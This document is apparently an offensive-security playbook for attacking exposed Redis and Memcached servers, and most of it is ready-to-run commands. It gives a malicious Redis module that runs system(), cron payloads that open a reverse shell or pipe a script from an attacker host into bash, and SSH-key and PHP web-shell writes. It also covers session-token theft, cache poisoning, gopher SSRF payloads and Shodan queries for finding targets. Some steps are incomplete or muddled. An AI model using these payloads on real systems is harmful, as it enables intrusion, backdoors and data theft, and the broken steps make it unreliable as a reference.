---
name: redis-memcached-exposure
aliases: ["redis-memcached-exposure"]
category: vulnerabilities
description: Redis and Memcached unauthorized access — unauthenticated command execution, data exfiltration, RCE via module loading and replication, cache poisoning, and SSRF pivot chains
depends_on: [rce, ssrf]
---

# Redis & Memcached Unauthorized Access

Redis and Memcached are in-memory data stores designed for trusted networks. Exposed to the internet without authentication, they become remote shell servers. Redis in particular has multiple documented RCE paths from unauthenticated access, and Memcached leaks arbitrary cached data including session tokens.

## Discovery

### Port Scanning

```
Redis default:    6379/TCP
Memcached default: 11211/TCP
Redis Sentinel:   26379/TCP
Redis Cluster:    16379/TCP, 16380/TCP
KeyDB (Redis fork): 6379/TCP, 6380/TCP
```

### Redis Detection

```bash
# Banner grab — Redis responds with plaintext
nc -nv <target> 6379 </dev/null
echo "PING" | nc -nv <target> 6379 -w 3
# Expected: +PONG

# Without netcat — using /dev/tcp in bash
exec 3<>/dev/tcp/<target>/6379
echo -e "PING\r\n" >&3
cat <&3

# INFO reveals server details
echo -e "INFO\r\n" | nc -nv <target> 6379 -w 3

# Check authentication requirement
echo -e "INFO\r\n" | nc -nv <target> 6379 -w 3 | grep -i "NOAUTH"
# If "NOAUTH Authentication required" -> password protected, try common passwords
```

### Memcached Detection

```bash
# Memcached stats command
echo -e "stats\r\n" | nc -nv <target> 11211 -w 3

# Version check
echo -e "version\r\n" | nc -nv <target> 11211 -w 3

# Stats items — see what's stored
echo -e "stats items\r\n" | nc -nv <target> 11211 -w 3
```

## Redis Attack Vectors

### 1. Data Exfiltration (Unauthenticated)

Even without RCE, unauthenticated Redis leaks data:

```bash
# Dump all keys
redis-cli -h <target> KEYS '*'

# Read key values
redis-cli -h <target> GET <key>
redis-cli -h <target> LRANGE <key> 0 -1
redis-cli -h <target> HGETALL <key>
redis-cli -h <target> SMEMBERS <key>

# Scan large databases without blocking
redis-cli -h <target> --scan

# Dump config
redis-cli -h <target> CONFIG GET '*'

# Check database count
redis-cli -h <target> CONFIG GET databases
redis-cli -h <target> INFO keyspace
```

### 2. RCE via Module Loading (Redis 4.x+, requires CONFIG access)

```bash
# Step 1: Compile a malicious Redis module (.so)
# Minimal module that executes system():
cat > module.c << 'EOF'
#include <stdlib.h>
#include <string.h>
#include "redismodule.h"
int CommandExec(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc != 2) return RedisModule_WrongArity(ctx);
    size_t len;
    const char *cmd = RedisModule_StringPtrLen(argv[1], &len);
    int ret = system(cmd);
    RedisModule_ReplyWithLongLong(ctx, ret);
    return REDISMODULE_OK;
}
int RedisModule_OnLoad(RedisModuleCtx *ctx) {
    RedisModule_Init(ctx, "shell", 1, REDISMODULE_APIVER_1);
    RedisModule_CreateCommand(ctx, "shell.exec", CommandExec, "write", 1, 1, 1);
    return REDISMODULE_OK;
}
EOF

# Compile for the target architecture
gcc -shared -fPIC module.c -o redis-shell.so -I/usr/include/redis

# Step 2: Upload the module
python3 -c "
import socket
s = socket.socket()
s.connect(('<target>', 6379))
# CONFIG SET dir to a writable location
s.send(b'CONFIG SET dir /tmp\r\n')
print(s.recv(1024))
# CONFIG SET dbfilename to our module
s.send(b'CONFIG SET dbfilename redis-shell.so\r\n')
print(s.recv(1024))
# Read the module file and encode
with open('redis-shell.so', 'rb') as f:
    module_data = f.read()
# Write as Redis DB backup
s.send(b'SLAVEOF NO ONE\r\n')
print(s.recv(1024))
# Actually upload the .so content
# ... (requires binary-safe upload — use redis-cli --pipe or scripting)
s.close()
"

# Alternative: upload via raw TCP with binary encoding
# The module .so file is written via the Redis DB dump mechanism
# Then loaded with: MODULE LOAD /tmp/redis-shell.so

# Step 3: Load the module and execute
redis-cli -h <target> MODULE LOAD /tmp/redis-shell.so
redis-cli -h <target> shell.exec "id"
```

### 3. RCE via Replication (Master-Slave)

Redis replication doesn't require authentication by default:

```bash
# Step 1: Set up a rogue Redis master on attacker-controlled server
# The rogue master will push malicious data to the target

# On attacker server:
redis-server --port 6666 --slave-read-only no

# Step 2: On the target, make it a slave of the rogue master
redis-cli -h <target> SLAVEOF <attacker_ip> 6666

# Step 3: Set the DB file path on the attacker master to write SSH key or cron
# On attacker server (the fake master):
redis-cli -p 6666 CONFIG SET dir /root/.ssh/
redis-cli -p 6666 CONFIG SET dbfilename authorized_keys
redis-cli -p 6666 SET payload "\n\nssh-rsa AAA...attacker_key...\n\n"
redis-cli -p 6666 SLAVEOF NO ONE

# Step 4: Trigger replication — target fetches the DB dump
redis-cli -h <target> SLAVEOF <attacker_ip> 6666
# The target saves the DB as /root/.ssh/authorized_keys

# Step 5: SSH into the target with the attacker key
ssh -i attacker_key root@<target>
```

### 4. RCE via Cron / SSH Key (Classic File Write)

If CONFIG SET works (Redis < 7.0 often allows it):

```bash
# Method A: Write SSH authorized_keys
redis-cli -h <target> CONFIG SET dir /root/.ssh/
redis-cli -h <target> CONFIG SET dbfilename authorized_keys
redis-cli -h <target> SET ssh_key "\n\nssh-rsa AAA...\n\n"
redis-cli -h <target> SAVE
ssh -i /path/to/key root@<target>

# Method B: Write crontab
redis-cli -h <target> CONFIG SET dir /var/spool/cron/crontabs/
redis-cli -h <target> CONFIG SET dbfilename root
redis-cli -h <target> SET cron "\n\n* * * * * /bin/bash -c 'bash -i >& /dev/tcp/<attacker>/4444 0>&1'\n\n"
redis-cli -h <target> SAVE

# Method C: Write to /etc/cron.d
redis-cli -h <target> CONFIG SET dir /etc/cron.d/
redis-cli -h <target> CONFIG SET dbfilename redis_backdoor
redis-cli -h <target> SET payload "\n\n* * * * * root curl http://<attacker>/shell.sh | bash\n\n"
redis-cli -h <target> SAVE

# Method D: Overwrite a web shell if web root is known
redis-cli -h <target> CONFIG SET dir /var/www/html/
redis-cli -h <target> CONFIG SET dbfilename shell.php
redis-cli -h <target> SET webshell "<?php system(\$_GET['cmd']); ?>"
redis-cli -h <target> SAVE
```

### 5. Lua Sandbox Escape (Redis scripting)

Redis Lua sandbox is not a security boundary:

```bash
# Execute arbitrary Lua — useful for data manipulation
redis-cli -h <target> EVAL "return redis.call('CONFIG','GET','*')" 0

# Lua can access the filesystem in some configurations
redis-cli -h <target> EVAL 'local f = io.open("/etc/passwd", "r"); return f:read("*a")' 0

# Load and execute a Lua script file
redis-cli -h <target> SCRIPT LOAD "$(cat malicious.lua)"
redis-cli -h <target> EVALSHA <sha1_hash> 0
```

### 6. Redis ACL Bypass (Redis 6+)

Redis 6+ introduced ACLs. Test for bypass:

```bash
# Check if ACL system is active
redis-cli -h <target> ACL LIST

# Test default user (before Redis 6, there's none)
redis-cli -h <target> --user default PING

# If ACL WHOAMI returns "default" with full permissions:
redis-cli -h <target> ACL WHOAMI

# Check if dangerous commands are disabled
redis-cli -h <target> ACL CAT dangerous
redis-cli -h <target> COMMAND INFO CONFIG MODULE SLAVEOF DEBUG
```

## Memcached Attack Vectors

### 1. Data Dump

```bash
# Dump all slab statistics
echo -e "stats slabs\r\n" | nc -nv <target> 11211

# For each slab class with items, dump keys
echo -e "stats cachedump <slab_id> <limit>\r\n" | nc -nv <target> 11211
# Example: echo -e "stats cachedump 1 100\r\n" | nc -nv <target> 11211

# Read a specific key
echo -e "get <key>\r\n" | nc -nv <target> 11211

# Automated dump script
for slab in $(echo -e "stats items\r\n" | nc -nv <target> 11211 | grep ':number' | awk -F: '{print $2}'); do
    echo -e "stats cachedump $slab 0\r\n" | nc -nv <target> 11211
done
```

### 2. Session Token Theft

Memcached is commonly used for session storage:

```bash
# Search for session-related keys
echo -e "stats cachedump 1 0\r\n" | nc -nv <target> 11211 | grep -iE '(sess|token|auth|login|user)'

# PHP sessions: keys like PHPREDIS_SESSION:*, sess:*, memc.sess.key.*
# Django sessions: keys like :1:django.contrib.sessions.cache*
# Rails sessions: keys like _session_id:*
# Spring sessions: keys like spring:session:*
```

### 3. Cache Poisoning

```bash
# Overwrite a cached value if the memcached has write access
echo -e "set <key> 0 3600 <length>\r\n<value>\r\n" | nc -nv <target> 11211

# If the application reads DB queries from cache:
# set sql_result_xxxx → inject malicious data that causes SQLi/XSS in app
```

### 4. Memcached as DDoS Amplifier

```bash
# Memcached UDP amplification (CVE-2018-1000115)
# Check if UDP is enabled (default on port 11211)
echo -e "stats\r\n" | nc -u -nv <target> 11211 -w 3

# If UDP enabled: stats command response is ~100x the request size
# Used in record-breaking DDoS attacks (1.7 Tbps in 2018)
```

## SSRF to Redis/Memcached Exploitation

When you have SSRF and the internal Redis/Memcached is the target:

### SSRF to Redis

```bash
# HTTP SSRF can talk to Redis using gopher:// or dict:// protocol
# gopher:// wraps raw TCP in URL path

# gopher://<target>:6379/_<url-encoded-redis-commands>
# Example: CONFIG SET dir /var/www/html then SAVE webshell
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASET%20webshell%20%22%3C%3Fphp%20system(%24_GET%5B'cmd'%5D)%3B%3F%3E%22%0D%0ASAVE

# dict:// protocol — another way to send raw commands
dict://127.0.0.1:6379/CONFIG:SET:dir:/var/www/html

# HTTP-based with CRLF injection
# If the SSRF endpoint has CRLF injection, inject Redis protocol
http://vulnerable.com/fetch?url=http://127.0.0.1:6379/%0D%0ACONFIG%20SET%20dir%20/tmp%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASET%20test%20test%0D%0ASAVE
```

### SSRF to Memcached

```bash
# gopher:// to memcached for data retrieval
gopher://127.0.0.1:11211/_get%20session_key_here%0D%0A

# Store a malicious session
gopher://127.0.0.1:11211/_set%20sess:admin%200%203600%20100%0D%0Aadmin%7Cuser_id%7Ci%3A1%3Badmin%7Crole%7Cs%3A5%3A%22admin%22%3B%0D%0A
```

## Testing Methodology

### Redis Testing

- [ ] Port 6379 open, responds to PING without AUTH
- [ ] INFO reveals version, OS, keyspace details
- [ ] KEYS * accessible, data exfiltration possible
- [ ] CONFIG GET * reveals full configuration
- [ ] CONFIG SET dir / CONFIG SET dbfilename — can we control file writes?
- [ ] MODULE LOAD — can we load arbitrary .so modules?
- [ ] SLAVEOF — can we set up rogue master replication?
- [ ] SCRIPT LOAD / EVAL — Lua execution possible
- [ ] DEBUG, MONITOR, CLIENT LIST — information leakage
- [ ] ACL LIST — if Redis 6+, what are the ACL rules?

### Memcached Testing

- [ ] Port 11211 open, responds to stats
- [ ] stats items / stats cachedump accessible
- [ ] get command retrieves arbitrary keys
- [ ] set command writes arbitrary keys (cache poisoning)
- [ ] UDP enabled (check for amplification)
- [ ] stats settings reveals memory limits, eviction policy

### SSRF Chain Testing

- [ ] Can the SSRF reach internal Redis/Memcached?
- [ ] Does the SSRF client support gopher:// or dict://?
- [ ] Can CRLF injection construct Redis protocol commands?
- [ ] Is there protocol-smuggling via HTTP request splitting?

## Validation

- **Unauthenticated access confirmed**: Connected and executed commands without AUTH
- **Data exfiltration**: Dumped all keys or cache data
- **RCE achieved**: Module loaded, SSH key written, or cron job executed
- **SSRF chain**: Reached internal Redis/Memcached from external SSRF

## Impact

- Full Redis/Memcached data exposure (session tokens, cached credentials, PII)
- Remote code execution on Redis host (module loading, file write, replication)
- Cache poisoning leading to application compromise
- DDoS amplification (Memcached UDP)
- Lateral movement from SSRF to internal infrastructure

## Pro Tips

1. Redis CONFIG SET is disabled by default since Redis 7.0's `protected-mode` — but thousands of older instances are still exposed
2. The Redis replication attack (SLAVEOF) doesn't need CONFIG access — only the ability to connect
3. Memcached `stats cachedump` is limited by slab class — iterate ALL slab IDs, not just the first few
4. gopher:// is the most reliable SSRF-to-Redis protocol — it wraps raw TCP cleanly
5. Redis modules must match the target's architecture AND Redis version — compile against the same Redis version headers
6. Memcached sessions often contain `user_id`, `role`, `csrf_token` — the keys to full account takeover
7. Redis `protected-mode` only blocks non-loopback connections — SSRF from localhost bypasses it
8. Shodan queries: `product:"Redis" -auth`, `product:"Memcached"`, `port:6379 -"NOAUTH"`
